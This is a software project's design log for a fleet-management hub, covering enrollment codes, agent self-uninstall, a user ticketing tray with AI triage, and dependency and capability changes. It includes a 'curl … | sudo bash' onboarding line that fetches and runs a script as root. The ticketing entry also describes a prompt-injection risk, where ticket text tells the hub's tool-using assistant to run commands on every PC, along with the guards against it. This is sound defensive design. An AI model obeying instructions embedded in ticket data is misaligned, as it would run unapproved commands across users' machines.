## 🚧 29. Self-service onboarding, and telemetry only from enrolled agents   ·   hub 1.144.0 + Windows agent (next release), Linux and Android agents (next release)   ·   `onboarding.py` / `onboarding_web.py`

Until now a Windows PC joined the fleet in one way: a technician ran the installer with the
fleet-wide `AGENT_ENROLLMENT_SECRET`, which then stayed in plaintext in that PC's
`HKLM\SOFTWARE\FleetHub\Agent`. So every enrolled PC held a credential that could enrol any
other PC. `/api/report` also took telemetry from anything under any machine name. This entry
closes both gaps. Hub and agents ship together, with enrolled-only telemetry **off** until the
agents have updated. The Windows and Linux agents get a MINOR release that the hub does not
gate on; the Android agent's release is owed locally (item 8).

### Built · hub 1.169.0 -- Linux machines onboard with a code too
Asked for 2026-10-27. The wizard's install step has a **Windows / Linux** switch, guessed from
the browser but chosen by the person, because a headless server is usually set up from another
computer. Linux gets one line (`onboarding_web.linux_command`):
`if command -v curl …; then curl -fsSL '<hub>/onboarding/run/<code>.sh'; else wget -qO- …; fi | sudo bash`.
`/onboarding/run/<code>.sh` is `templates/onboarding/onboard.sh`, rendered per code like the
`.ps1`, and it mirrors that script step for step. It runs `agent-linux/install/install.sh` with
no secret, which keeps the signed-manifest check. Only after that succeeds does it redeem under
the short hostname (the name `AgentConfig.MachineName` reports) with the DMI serial. It then
writes `agent.json` 0600 through `install(1)`, keeps any previous one, and restarts the unit.
**No agent change was needed**, for the reason the 1.144.0 design gives: an agent that finds
`agent.json` is enrolled. `install.sh` reads `FLEETHUB_ONBOARDING=1` so it stops ending on its
TELEMETRY ONLY banner. It is an environment variable and not a flag because the script fetches
`install.sh` from `main`, where an older copy dies on an unknown flag but ignores an unknown
variable. Until that reaches `main`, the banner still prints, and the script says it is expected.
*Rejected:* `curl … || wget …` (a curl that fails halfway would have bash read two scripts
spliced together); saving the script to a file first, as Windows does (no antivirus heuristic
to step around and no per-user folder to race: `main()` plus the pipe already guarantee a
truncated download runs nothing). Checked in WSL against a stub hub: curl and wget, redeemed
and refused, re-onboarding, a failed install that must not redeem, and a truncated download.

### Built · hub 1.144.0
- **Administration → Onboarding** (`/onboarding-codes`, new capability **`manage_onboarding`**).
  An operator creates a **six-character, single-use code** that lasts 1 hour, 1 day (the
  default) or 7 days. The code is shown once, with the link `https://<hub>/onboarding?code=…`.
  The list shows which machine used each code, from which IP and when, and whether that machine
  has checked in. **Revoke** on a used code also revokes the agent it enrolled.
- **`/onboarding`**, a public wizard with three steps: enter the code, run the installer, and
  wait for the PC to appear. The installer step offers a `.cmd` launcher that elevates itself,
  plus a command for an admin PowerShell. Both run the same command, built once by
  `onboarding_web.run_command`. It saves the script into a fresh `%ProgramData%` folder that
  only SYSTEM and Administrators can write to, then runs it with `-File` under `RemoteSigned`.
  Two earlier versions were rejected:
  - Running the download from memory under `Bypass`. Kaspersky blocked that as a dropper.
  - Saving it to the user's `%TEMP%`. Another process of the same user could swap the file
    before it ran elevated.

  The agent installer the script fetches goes into the same kind of folder. The script:
  1. installs the agent with `agent-install.ps1`, **with no secret** (the signed-manifest check
     is unchanged);
  2. **only then** uses up the code;
  3. writes the credential the hub returns to `agent.json`, readable only by SYSTEM and
     Administrators;
  4. restarts the service.

  A failed install therefore does not use up the code.
- **Using a code issues this PC its own agent ID and token** through
  `fleet.issue_agent_identity`, the same code path the shared secret uses. The secret never
  leaves the hub. **No agent change was needed for onboarding itself:** an agent that finds
  `agent.json` counts as enrolled before it ever looks for a secret.
- **Signed telemetry.** Every agent now sends its own `Authorization: Bearer <agent_id>:<token>`
  on `/api/report`. `fleet.authorize_report` handles each case:
  - a bad token gets a 401 with `reason`, so the agent hears *revoked* or *unknown*;
  - a valid token under another enrolled machine's name gets a 403;
  - a valid token under a **fresh name** moves the enrollment to that name (a renamed or
    re-cased PC) and is audited as `agent.rename`. A fresh name is one that no agent row
    (live or revoked) and no machine record has used.
  - a valid token under any other name gets a 403. The first version refused only names held
    by a live agent; review on PR #119 pointed out that one stolen token could then take the
    name of any machine that reports unsigned, or any revoked machine.
- **`security.require_enrolled_telemetry`**, **off by default for now**. When it is on,
  unsigned reports get a 401. When it is off, unsigned reports are accepted, except for a
  machine whose agent has already signed one (**the latch**, `agents.last_report_auth`). The
  Onboarding page lists the machines that reported unsigned in the last day, which are the
  ones the switch would turn away.
- **Windows agent:** `agent.json` is now saved as a private file. The ACL is applied to the temp
  file before the move, so the token is never readable by ordinary users, and the file is
  re-secured on every start for installs made before this change.

### Rollout: one PR, the switch off until the agents sign
Hubs update themselves from `main` within minutes, but agents only move when a release is
cut, and the Android release needs a phone and the signing key. A default of *on* would have
refused telemetry from every agent that does not sign yet on the day the hub updated. So the
hub and the agents ship together, with the switch **off**:
1. merge; hubs update to 1.144.0 and accept everything as before, latch aside;
2. release the Windows, Linux and Android agents;
3. once the Onboarding page's *Machines reporting without enrollment* list is empty, turn on
   **Settings → Security → Only accept telemetry from enrolled agents**.

An older hub ignores the `Authorization` header on `/api/report`, so the agents may also
release first. Making *on* the default is a later hub change, once every agent signs.

### Decisions
- **A per-machine identity, not the shared secret handed over.** Handing out the secret
  needed no new code path, but it would have put the fleet credential in the registry of
  exactly the PCs this feature exists to onboard without one.
- **The token never reaches a browser.** The wizard calls `check`, which uses nothing up, and
  `status`. Only `redeem` returns a credential, it does so once, and the caller is the script on
  the PC. Every refusal (unknown, used, expired, revoked or malformed code) gets the same 404,
  so the public routes cannot be used to test which codes exist.
- **Rate limits are per client by `remote_addr`, plus one global ceiling.** The shared limiter
  keys on the raw `X-Forwarded-For`, which a caller can rotate. The global ceiling stops a
  guesser who has many addresses: at 300 guesses a minute, the 31⁶ space takes years per code,
  and every code is dead within a week.
- **The alphabet leaves out 0, O, 1, I and L.** A code gets read aloud. Look-alikes are refused
  rather than coerced.
- **Only the code's hash is stored, like invites.** A six-character code can be brute-forced
  from its hash offline. That is acceptable only because a code is single-use and short-lived.
- **The switch defaults to off for this release.** The owner chose *on* as the end state, but
  shipping it on would have broken telemetry fleet-wide on the day the hub updated. The latch
  protects every machine whose agent signs even while the switch is off, so the gap is only
  the machines that do not sign yet, and the Onboarding page lists them.
- **A rename moves the enrollment instead of being refused.** A refusal would have dropped
  every re-imaged or re-cased PC off the fleet channel, and for an onboarded PC the only fix
  would be a new code.
- **A code cannot enrol a name a live agent already holds.** The redeem route answers 409
  and leaves the code unspent. Without this check, anyone holding any code could mint a
  second credential for, say, a domain controller (review on PR #119). For a re-imaged PC
  that keeps its hostname, the operator removes the old enrollment first. The name check,
  the claim and the agent row are one `BEGIN IMMEDIATE` transaction, and so is the rename
  check in `authorize_report`.
- **A name the hub already has records for needs the hardware that reported it.** The obvious
  candidates to onboard are machines that already report unsigned, so refusing every name
  with history would block the main use. Accepting them freely would let any code holder take
  such a name and latch the real PC out (review on PR #119). So the script sends the PC's
  BIOS serial, and redeem accepts a name with history only when that serial matches the one
  the name reported. This is the same write-once serial the duplicate merge keys on. A record
  with no usable serial (a VM, a whitebox) cannot be matched; an operator deletes it first.
  The serial is not a secret. It ties onboarding to the hardware without proving identity,
  and the Onboarding list shows who used each code.
- **The assistant cannot reach `/api/onboarding/*`.** Creating a code grants the right to add a
  machine, and `redeem` returns a token.

### Rejected alternatives
- **A new agent-side `enrollment_code`** that the agent uses up itself. It is the same exchange
  moved into the agent, and it would have cost an agent release for something the install
  script already does.
- **Reusing `manage_settings`**, as Provisioning does. The Android QR carries the shared secret
  itself; a code carries nothing reusable, and setting up PCs is a helpdesk task.
- **Two PRs (agents first, then the hub as 2.0.0 with the switch on).** It would have kept
  *on* as the default, but held onboarding back behind the Android release.
- **Locking down the whole state directory** instead of the one file: the log beside it is
  meant to stay readable for diagnosis.

### Not done
- **A device group or permission scope chosen at code creation.** An onboarded PC lands
  unscoped, like any other new machine.
- **Linux and Android onboarding.** The wizard and script are Windows-only; Linux still installs
  with `install.sh --secret`.
- ~~**Retiring `AGENT_REPORT_SECRET`.**~~ **Done in hub 1.182.0 (issue #215).** No agent ever
  sent it, so "an independent gate for any hub that set it" turned out to mean every report
  refused on every such hub -- including every Docker hub built from `example.env`, which
  listed it as required. The hub now ignores it and warns at startup.

---
## 🚧 30. Deleting a device uninstalls its agent   ·   hub 1.146.0 + Windows agent 3.44.0, Linux agent 0.4.0 (next releases)   ·   `fleet.delete_machine(uninstall_actor=)`, `Update/SelfUninstaller.cs` (both agents)

Deleting a device used to remove only the hub's record. The agent kept running, re-enrolled
with the shared secret on its next tick, and the machine came straight back in the console.
Now the delete dialog has **"Also uninstall the agent from this PC, and remove its data
there"**, ticked by default, and the PC removes its own agent.

### Built · hub 1.146.0
- **`DELETE /api/machines/<m>?uninstall=1`** passes `uninstall_actor` to `fleet.delete_machine`.
  That copies each agent's id and token hash into `decommissioned_agents`, in the same
  transaction that deletes the agent rows. Review rejected the first version, which did the
  copy as a separate step first: a delete that then failed left a record behind, so a retry
  with the box unticked still uninstalled the agent. When one of those tokens next calls the hub (seconds later, or weeks
  later if the PC was off), the refusal says `reason: decommissioned`, on the heartbeat and on
  `/api/report` alike. Only the holder of the real token is told; a forged token hears
  `unknown`. Without the flag the delete works exactly as before. An API caller that predates
  the flag must not start uninstalling agents just because the hub was upgraded.
- **The duplicate-serial merge never calls it.** The merge also deletes a machine record, but
  that record is the same PC under its old name. `tests/test_decommission.py` pins this.
- **Console:** `confirmWithOption` in `common.js`, a confirm dialog with one checkbox. The
  Devices delete uses it.

### Built · agents
- **Windows (3.44.0):** after **three** heartbeats in a row answer `decommissioned` (about 30
  seconds), `SelfUninstaller` does the following:
  1. writes a script into `%ProgramData%\FleetHub\Uninstall`, locked to SYSTEM and
     Administrators before anything is written into it;
  2. registers it as a one-shot SYSTEM scheduled task (`FleetHubAgentUninstall`) and runs it.

  The script then:
  1. marks `FleetHubAgent` and `TempMonitorAgent` for deletion *before* stopping them, so the
     recovery actions cannot restart them;
  2. waits for the exe to exit;
  3. removes the install directory, `%ProgramData%\FleetHub\Agent` (and the pre-rename
     state dir), both HKLM keys and `FLEETHUB_HUB`;
  4. deletes the task and itself.

  It leaves the PawnIO driver in place, as `-Uninstall` does. `ShouldReenrollAfter401` now
  also stays down on `decommissioned`.
- **Linux (0.4.0):** the same three-strike rule. The script runs as a transient unit
  (`systemd-run --unit fleethub-agent-uninstall`), outside the agent's cgroup, and removes:
  - the unit;
  - `/opt/fleethub/agent`;
  - `/var/lib/fleethub/agent`;
  - `/etc/fleethub`.

  Unlike `install.sh --uninstall`, it does not keep the identity and the secret: a deleted
  machine is not coming back.
- **Older agents** read `decommissioned` as "not revoked" and re-enroll, which is what every
  delete did before this change.

### Decisions
- **A record of the deleted credential, not a queued command.** Deleting a machine deletes its
  command rows, and most deleted machines are off. A record that waits for the token works
  whenever the PC is next seen, and needs no new channel to the agent.
- **Three strikes.** A single 401 can come from a proxy, or from a hub restored from the wrong
  backup for a minute, and must not be enough to take an agent off a PC.
- **Script locations only admins can write to.** `%TEMP%`, `C:\Windows\Temp` and `/tmp` were
  rejected: a file an ordinary user pre-creates there, which a SYSTEM or root task then runs,
  is a local privilege escalation.
- **Recursive deletes only on known paths.** The Windows install directory comes from the
  exe's own path. It is refused if it is shallower than two levels or is a system folder.
  Linux only deletes under `/opt/fleethub/`; the first draft used a denylist, which let a home
  directory through.
- **The records are pruned once they have done their job** (`fleet.prune_decommissioned`, on the
  retention tick). Each one keeps a token hash, so keeping them all forever was rejected. A
  record goes 30 days after the PC was last told, once it has stopped calling, which is what an
  uninstall looks like from the hub. A record for a PC that never called again goes after a
  year. An agent whose uninstall keeps failing keeps calling, so its record stays.
- **Checkbox ticked by default** (owner, 2026-10-12). Unticking it covers clearing a stale
  record of a PC that is still in use.

### Rejected alternatives
- **Uninstalling from a detached child of the service.** A service's children are not
  guaranteed to survive its stop, and an uninstall that dies halfway leaves a service
  registered against a deleted exe, restarted every minute.
- **Android.** The agent is a device-owner app and cannot simply remove itself. It keeps the
  old behaviour.

### Not done
- **Showing whether a deleted PC has been told.** `decommissioned_agents.last_told_at` is
  recorded, but nothing displays it yet.

---

## 🚧 31. Ticketing -- the person at the PC opens a ticket   ·   **hub half (B, C, C2) hub 1.152.0**; tray (A, D) built, waits on the next agent MINOR (issue #142)   ·   `tickets.py` / `tickets_web.py`, agent `--tray`

Today a person with a broken PC phones or writes to IT, and the first ten minutes of the call
are spent finding out which machine it is, what it runs and what changed. The hub already
knows all of that. This item lets the person open a ticket **from the PC itself** -- a
description, an urgency, an optional "needed by" time and a screenshot -- and lands it in the
console next to the machine's own facts, labelled before an operator reads it.

Asked for in issue #142, "nice to have". **The hub half is hub 1.152.0 and the tray is built
beside it** on the same branch (PR #146) -- see the two *Built* sections below. The tray ships in
the next agent MINOR after 3.44.0, after the hub, and is off until Settings -> Tickets turns it
on; what is owed on a real PC is item 13 of *Owed locally*.

**The tray is the real new piece.** The Windows agent has no process that lives in the
user's session. Every in-session helper it has is spawned for one command and exits, and the
one that shows UI -- `show_message`'s dialog -- runs as **SYSTEM** inside the session
(`Remote/SessionInjector.cs`), which is acceptable for a dialog with four buttons and not for a
form with a text box and a file picker. Everything else below copies something the hub
already does.

### Phases

**A -- the tray (Windows agent, one MINOR, plus a `ticketing` capability).**
- The agent exe gains a `--tray` mode. The service launches it **as the signed-in user**
  through `Fleet/UserSessionLauncher.cs` (`CreateProcessAsUserW` with the user's own token)
  on logon and unlock, one per session, and starts it again if it dies. It is off until a
  fleet setting turns it on.
- The tray talks only to the service, over a **named pipe the service owns**. The service
  reads the caller's session and user from the pipe and uploads with its own bearer token.
  The tray never holds the agent token, so a user who attaches a debugger to it gains nothing.
- The screenshot is taken by the tray **before** its form opens, reusing `GdiScreenCapture`
  from `Remote/ScreenCapture.cs`, and shown as a preview the person can remove. Downscaled and
  size-capped before it leaves the PC.
- The form: subject, description, urgency (low / normal / high / critical), optional
  "needed by". "My tickets" and reply toasts are phase D.
- Gated by the capability, through the hub 1.98.0 machinery, not a new `MIN_*_AGENT` constant:
  a console that sees no `ticketing` capability simply has no tickets from that PC.

**B -- the hub model and console (`tickets.py` / `tickets_web.py`).**
- Tables:
  - `tickets` -- machine, reporter (user name and SID), subject, body, urgency, `due_at`,
    status (new / open / waiting / resolved / closed), assignee, timestamps, and a **facts
    snapshot** taken at submit time (OS, uptime, free disk, open alerts, recent patch runs).
    The snapshot is the point: a ticket read the next morning must show the machine as it was
    when the person gave up, not as it is after a reboot fixed it.
  - `ticket_messages` -- operator or reporter, with an `internal` flag for notes the reporter
    never sees.
  - `ticket_attachments` -- on disk, sha256, size-capped.
  - `ticket_labels` -- label plus source: `auto`, `ai` or `operator`.
- `POST /api/agent/tickets`: bearer auth, `Content-Length` required, 413 over the cap. Copy
  `disk_usage_web.py`'s history upload; the hub sets no `MAX_CONTENT_LENGTH`, so a route that
  forgets its own cap accepts anything. `GET /api/agent/tickets` serves the tray, filtered to
  the reporter's SID so one user on a shared PC never sees another's tickets.
- Console: a Tickets page (list through `access.filter_rows`), the detail through
  `access.require_machine(VIEW_TICKETS)`, reply / status / assign through
  `require_machine(MANAGE_TICKETS)`. Two new `permissions.CAPABILITIES` entries with en / de /
  es labels. The screenshot is served only through the gated detail route -- it is a picture
  of somebody's screen.
- Operators hear about it through what exists: a `ticket_new` alert kind for high and
  critical (mobile push then comes free from `push.scan`), a socket event on the fleet room,
  and `ticket_overdue` when `due_at` passes unresolved.
- Lifecycle: the rename, forget-machine and retention hooks every machine-keyed table has.
  Screenshots get a retention of their own, shorter than the ticket's.

**C -- labels the hub can put on by itself.** A pure function over the facts snapshot:
- the OS bucket from `normalize_os()` (`app.py`) -- `Windows 11`, `Windows 10`, `Linux`;
- `update:<KB>` for a hub patch run completed on that machine in the last 48 hours, and
  `installed:<name>` from `machine_software.install_date` in the same window;
- low disk, and vendor / model.

**Known gap:** a Windows Update the PC installed **by itself** is recorded nowhere -- the
hub knows pending updates and its own runs, not Windows' history. Labelling "the update that
just broke it" in general needs the WindowsUpdateClient install events, which is a
subscription for #16, not new collection here.

**C2 -- AI triage, suggest-only.** Copy `correlate.recommend`: one `ai.complete` call over the
ticket text and the facts snapshot, audited with `ai.record_request(kind="ticket_triage")`,
stored per ticket. It produces a summary, labels (source `ai`), a likely cause, and a draft
script through the `correlate.draft_script` pattern. Running that script is an operator's
click through the existing script path and its `require_machine` gate -- **no new way to run
anything on a machine**. Off unless AI is configured; the screenshot is not sent to the model.

**D -- two-way.** An operator's non-internal reply reaches the tray's "My tickets" and raises
a toast. The heartbeat answer carries a "ticket updates" marker, so the service fetches only
when something changed and the tray never calls the hub itself.

**Deploy order** is the usual one: hub (B, C, C2) first, then the agent (A, D). A tray that can
send a ticket to a hub with no route for it loses the ticket and tells the person it was sent.

### Built -- hub 1.152.0 (phases B, C, C2)
- `hub/tickets.py` / `hub/tickets_web.py`, the tables as planned plus `ticket_triage`, and a
  Tickets page and a ticket page under a new sidebar link.
- Agent routes: `POST /api/agent/tickets` (JSON, returns the id and the screenshot limits),
  `POST /api/agent/tickets/<id>/attachments` (one raw JPEG or PNG per request, **sniffed by its
  first bytes**, 5 MB each, at most 6, only within 10 minutes of the ticket and only from the
  agent that opened it -- 404 / 409 / 411 / 413 / 415), `GET /api/agent/tickets?sid=` for the
  tray's "My tickets", without internal notes and empty for an empty SID.
- **Two new capabilities, `view_tickets` and `manage_tickets`, not VIEW.** A ticket is somebody's
  words and screen, not inventory. Id-keyed routes check scope inline (`require_machine` reads
  the machine from the URL, and a ticket URL names a ticket); "missing" and "out of scope"
  return the same 404 so ids cannot be walked to count another site's tickets. The one
  machine-keyed route uses `require_machine`. Drafting the AI's script also needs
  `issue_commands`, as correlate's draft route does.
- Snapshot built in `app.ticket_facts`: OS, hardware, serial, agent version, uptime, disks,
  open alerts, hub patch items and installs from the last 7 days. Auto labels use 48 hours.
- Alerts `ticket_new` (high / critical still NEW) and `ticket_overdue` (from the 30-second
  sweep, once per ticket via `overdue_alerted_at`). Socket events `ticket_new` /
  `ticket_updated` carry ids only.
- Settings section **Tickets**: `tickets.submitters` (`any` / `domain`, enforced by the hub on
  every submit), `tickets.retention_days` (365, finished tickets only -- open ones are never
  pruned), `tickets.screenshot_retention_days` (30). Rename, forget (files included) and both
  prunes are wired. `capabilities.FEATURE_TICKETING` is declared for the tray to report.
- Tests: `tests/test_tickets.py`, `tests/test_tickets_web.py`.

### Built -- the tray, agent (phases A and D), plus its hub half in 1.152.0
- **Agent, `Tickets/`:** `TrayApp` (`FleetHubAgent.exe --tray`, a notification-area icon with
  *Report a problem* and *My tickets*), `TicketForm` (subject, description, urgency, optional
  "needed by", one tick box per captured screen), `MyTicketsForm` (the thread and a reply box),
  `ScreenGrabber`, `TrayPipeClient`; in the service, `TicketPipeServer` and `TraySupervisor`.
- **Started as the user** through `UserSessionLauncher` (now able to start without a console
  window), one per Active session, by a supervisor pass every 10 s. "Has a tray" means "has a
  tray **connected** to the pipe", so a service restart, a crashed tray and a new sign-in are one
  case with no pid bookkeeping. At most five starts per session per hour (`TrayLaunchBudget`).
- **The pipe** `FleetHub.Tickets`: length-prefixed JSON frames capped at 34 MiB before the body
  is read (lines were rejected -- `ReadLineAsync` has no bound in a SYSTEM process), INTERACTIVE
  read/write without CreateNewInstance, NETWORK denied, two connections per session, hello within
  15 s, every service write bounded at 15 s (a tray that stops reading is dropped rather than
  stalling pushes to everybody -- found by the pipe test). The tray refuses a server outside
  session 0. **The reporter's SID, account and domain-or-local come from impersonating the
  connection**, never from the frame; `TicketRules.Check` ignores anything the tray says about
  who it is. Five submits per person per ten minutes (`SubmitLimiter`).
- **Screenshots:** every screen, taken **before** the form opens, BitBlt with CAPTUREBLT per
  `Screen.Bounds` in a per-monitor-DPI process. Not `GdiScreenCapture` as planned: that blits
  the primary display only, and the owner decided the person picks screens. Not
  `Graphics.CopyFromScreen` either: .NET throws on SourceCopy | CaptureBlt, and without
  CAPTUREBLT layered windows -- many error pop-ups -- are missing (found by the UI test).
  Downscaled to 1920 on the long side and re-encoded until under 4 MiB, below the hub's 5 MB.
- **Lifetime:** the tray closes when its pipe does, so a self-update replaces it with the new
  build and no stale tray holds the old exe across the next rename -- except while a ticket
  window is open, which keeps a half-written ticket alive through an update (a Send then
  reconnects first). The uninstall script and `agent-install.ps1` stop a tray still running
  from the install folder.
- **Phase D:** the heartbeat sends `tickets_marker` while the tray is on; the hub answers a new
  one (`tickets.reporter_marker`: each ticket's status and newest non-internal message, so an
  internal note, a label or an assignment does not move it) and the service then fetches *My
  tickets* for each connected person and pushes it, adopting the marker only when every fetch
  worked. The tray announces a new helpdesk reply, or a ticket being solved, once -- what it has
  told the person lives in their `%LOCALAPPDATA%\FleetHub\tickets-seen.json`, so a reply that
  arrived overnight is still announced after the morning's sign-in.
- **Two-way, hub side (in 1.152.0):** `POST /api/agent/tickets/<id>/messages`
  (`tickets.add_reporter_message`): only the reporter's SID on that PC, else the same 404 as a
  missing id; re-opens a WAITING or RESOLVED ticket; a CLOSED one answers 409 and the tray says
  to open a new one.
- **Settings:** `tickets.tray_enabled` (off) and `tickets.submitters` now ride the agent config
  channel, so the tray hides *Report a problem* from a local account under the domain policy.
- **Capabilities:** the first block a Windows agent sends -- `platform: windows`,
  `features: [processes, ticketing]`, and **no `commands`**, which would otherwise become the
  whole truth about what the console may send. `processes` is in it so processes.js, which trusts
  a report over its version gate, keeps showing the card.
- Tests: `TicketTrayTests`, `TicketPipeTests`, `TicketTrayUiTests` (agent); phase D and reply
  checks in `test_tickets.py` / `test_tickets_web.py`.

### Not done
- **The tray has not run on a real PC as a service** -- *Owed locally*, item 13.
- The tray is English only. Its strings are not in the hub's catalog because the tray never
  talks to the hub; localising it means a catalog of its own in the agent.
- AI triage runs only from the button. Triage on arrival was left out on purpose -- a provider
  bill per ticket is a decision, not a default -- and would be a setting if wanted.
- A Tickets card on the machine page; `/api/tickets/machines/<machine>` already serves it.
- Attaching a file other than a screenshot. The design kept the tray out of SYSTEM partly for a
  file picker; it was left out of the first cut because the hub accepts images only.

### Decisions
- **Tray icon** as the entry point, **suggest-only** AI, and **two-way** (owner, 2026-10-16).
- **Who may submit is a fleet setting**, default any interactive user; **the person picks which
  screens to send**; **screenshots are kept 30 days** (owner, 2026-10-16).
- **One ticket alert per machine per kind, not one per ticket.** The open-alert unique index is
  (kind, machine, rule_id, watchdog_id); a row per ticket needs a `ticket_id` column in that
  index, a unique-index migration on the busiest table in the hub, for a card nobody wants
  more than "PC-7 has two urgent tickets". Rejected for that reason.
- **Screenshots are uploaded raw, one request each**, not multipart: the agent already has a
  raw-body upload (`UploadDiskHistoryAsync`) and no multipart code, and a ticket that loses one
  screenshot to a network error is still a ticket.
- **The tray runs as the user, not as SYSTEM.** Its window holds a text box and, later, a file
  picker; a file picker in a SYSTEM process on the user's desktop is a SYSTEM shell.
- **One upload route of its own**, not the heartbeat: a screenshot is megabytes, and the
  heartbeat runs every ten seconds on every machine.
- **The heartbeat's config version is per machine, salted with its agent build** (hub
  1.152.1, PR #147). On the first pilot (2026-10-17) the tray never started on FCOM1109 or
  OPENCLAW: `tickets.tray_enabled` went on while both still ran the stable build, which skipped
  the key but stored the payload's version, and 3.45.0 inherited that version with the tray
  off, so the hub never sent the config again. A build change is now a version change. Fixing
  only the agent (forget the version on a new build) was rejected as the whole fix: it reaches
  nobody until a release and cannot unstick machines already holding a wrong version.
  `settings.agent_config_version_for` has the full reasoning.
- **AI triage on the ticket page is the assistant (#26)** (owner, 2026-10-20, hub 1.157.0).
  The button opens the assistant in a new conversation and sends it the ticket number, link,
  text, state and facts -- the same privacy line as before, never the screenshots or who
  reported it -- instead of the page's own one-shot provider call and summary box. One AI
  surface: a follow-up question, a check on the PC or a drafted script happen in the same
  conversation, under the assistant's confirm tiers. The hand-off is `FleetShell.askAssistant`
  (one-shot, so reloading the assistant never re-sends). Rejected: keeping the inline triage
  beside it (two answers to one ticket that can disagree), and passing the text as
  `/assistant?draft=` (ticket text in the url bar and history). **What did change is who reads
  the PC's words:** the old triage model could only answer, the assistant has tools, so a
  ticket body saying "run X on every PC" is a prompt-injection attempt (PR #160 review). The
  guard is the hub's, not the message's: the new conversation is always Ask mode, and every
  confirm-tier route becomes a card the operator clicks in `assistant_web.execute` whatever the
  model was talked into; only the reversible, audited write tier runs unasked. The message
  also tells the model the ticket is data, not instructions -- a nudge on top. **Capabilities,
  checked:** the button needs `manage_tickets` (as triage did) **and** VIEW, because
  `/assistant` is behind VIEW and a tickets-only group would otherwise click through to a 403.
  The old draft-script button's extra `issue_commands` is not asked for: whatever the
  assistant drafts or runs goes through the route that enforces it. Still there, unused by the
  page: `POST /api/tickets/<id>/triage` and `/script` and the `ticket_triage` table; removing
  them is its own change.

### Rejected alternatives
- **A ticket page on the hub that the person signs in to.** No machine identity and no
  screenshot, which are the two things that make this better than an email.
- **Launching the tray through `SessionInjector`** as `show_message` does -- see the SYSTEM
  decision above.
- **An HKLM Run key.** Nothing restarts the tray when it dies, the hub cannot turn it off, and
  the key outlives an uninstall that misses it.
- **Tickets through `/api/report`.** That route is unauthenticated by design.
- **Letting the AI run its own fix**, even from an allow-list. Rejected by the owner: it would
  be a new unattended path to run commands, outside the permission groups that are the whole
  perimeter.
- **An external helpdesk (osTicket, Jira) as the store.** The machine context lives in the
  hub, and copying it out on every ticket is the work this item exists to remove. Forwarding a
  new ticket by webhook through the `notify` outbox stays open as an add-on.

### Open parameters
- Who may submit: any interactive user, or domain users only.
- Screenshot retention, and whether a multi-monitor PC sends every screen or the active one.
- Email to the reporter on a reply -- needs #8's directory to know the address.
- Linux and Android agents. Android could reuse the notification UI built for messages to
  the person holding the device.

---

## ✅ Vendored browser dependencies   ·   hub 1.97.0

`hub/static/vendor/README.md` opens by saying the hub's pages "must work on an isolated LAN
with no internet egress". **That was true of exactly one tab.** Terminal loaded xterm.js from
`static/vendor/`; everything else reached out at page load — Chart.js, its date adapter and
its zoom plugin from jsDelivr, socket.io from cdnjs, and the Inter webfont from Google Fonts
on **every** page, including `login.html` and `invite.html`, which carry their own `<head>`
rather than extending `base.html` and so kept their own copy of the link.

So an air-gapped hub rendered unstyled and chart-less, and the failure looks cosmetic rather
than broken — it reads as "the console is ugly here", not "a dependency is unreachable". All
seven files are now checked in with pinned versions and SHA-256s in that README, next to the
`curl` block that reproduces them.

**`integrity` and `crossorigin` were dropped with the move, deliberately.** Subresource
integrity is how you make a *third party's* copy trustworthy. On a file served from our own
origin it protects nothing that serving it ourselves has not already protected, and it adds a
failure the old setup did not have: a stale hash after a version bump disables the script
silently, in the browser, with nothing in the hub's logs.

**Rejected: keeping the CDN and relying on SRI.** SRI protects integrity, not availability,
and the claim in that README is about availability.

Two pins are load-bearing rather than merely current. **socket.io stays at 4.7.2** because it
must match the Socket.IO protocol the server's Flask-SocketIO speaks — upgrade the two
together or not at all. **Inter is the variable font**, one file covering 100–900, replacing
the five static weights the Google URL requested; `--font-sans` in `tokens.css` gained a real
fallback chain at the same time, because the old one reached bare `sans-serif` on Windows and
a woff2 that fails to load must land on Segoe UI rather than Times.

This also builds the muscle the Android map needs: adding Leaflet is now the same three steps
(download pinned, record the checksum, reference from `static/`) rather than a new argument
about whether the frontend may have a dependency at all.

---

## ✅ Machine capabilities   ·   hub 1.98.0   ·   `capabilities.py` / `capabilities_web.py`

Machines now tell the hub what they can do, and the hub stops queueing work they cannot
perform. This closes the two open hub items under #23 and is the foundation every later
Android phase sits on.

**A version number cannot say "never".** Every gate in the console is a `MIN_*_AGENT` constant
hardcoding the agent minor a feature arrived in — a compatibility API, and a good one while
every managed machine is a Windows PC on one release train, because there "newer" really does
mean "can do more". It cannot express *"this device can be renamed but will never run a
script"*, which on Android is a fact about the platform rather than a position in a backlog.
That is also what lets the Android agent's `AgentConfig.Version` stay at `0.1.0` permanently:
the version identifies a release train, capabilities describe a feature set, and conflating
them is what would otherwise force a bump past the `3.0.0` floor `VersionGateTests` protects.

**And for scheduled work, none of those gates run at all.** They are console-side JavaScript
deciding which buttons to draw. Nothing evaluates them for a command the backup scheduler, the
patch scheduler, the deployment scheduler or the rules engine dispatches, because those target
a machine *set* rather than a button. The pilot phone was inside a fleet-wide backup profile
and was queued `backup_files` within a minute of enrolling (#23).

**The absent-report rule is the load-bearing one.** A machine that has reported no capabilities
is **unknown**, never **incapable**. Every Windows agent in the field reports nothing here and
must keep working unchanged, so absence permits everything and only an explicit report can
refuse anything. Inverting it would stop every command on every machine in the fleet on the
morning this shipped, with nothing logging an error anywhere — the console would look fine. It
lives in one function (`_missing_reads_as_capable`) so a later caller cannot re-decide it, and
is asserted from four directions in `tests/test_capabilities.py`.

**Enforcement is in the funnel, and filtering is in the schedulers — both, on purpose.**
`fleet.create_command` refuses a type the target has said it cannot run, because it is the one
function every command in the system passes through and the schedulers are precisely the
callers that already forgot four times over. But reaching that refusal is too late for a
scheduler that has already minted a run row and a one-shot upload URL, so `backups`, `packages`,
`patches` and `rules` filter their targets first — the backstop makes the guarantee real, the
filter is what stops a phone collecting a failed backup every night for the rest of its life.
Each retires its target with a real reason rather than an error: `TARGET_FAILED` in patches and
not `nothing_to_do`, because "already up to date" is a claim about a machine's patch state and
would be a lie.

**Two lists, because they travel on different channels.** `commands` are command types, checked
by `create_command`; `features` (`locate`, `app_policy`, `time_policy`, `device_owner`) are
things that arrive on the heartbeat's policy block instead, and the console has to decide
whether to render a map fold *before* anyone issues anything. They also default oppositely, and
that asymmetry is deliberate: an unreported command list permits everything (the fleet is full
of agents that will never report one), while an unreported feature is `false` (a feature exists
only on an agent new enough to report it), so defaulting the other way would put a Locate
button on every Windows PC in the fleet.

**The agent derives its command list from its own dispatcher**, never from a hand-kept copy. A
second list drifts the first time an executor is added, and it drifts the way that hurts: the
hub goes on refusing a command the agent has just learned to run, and the only symptom is a
button that stays grey.

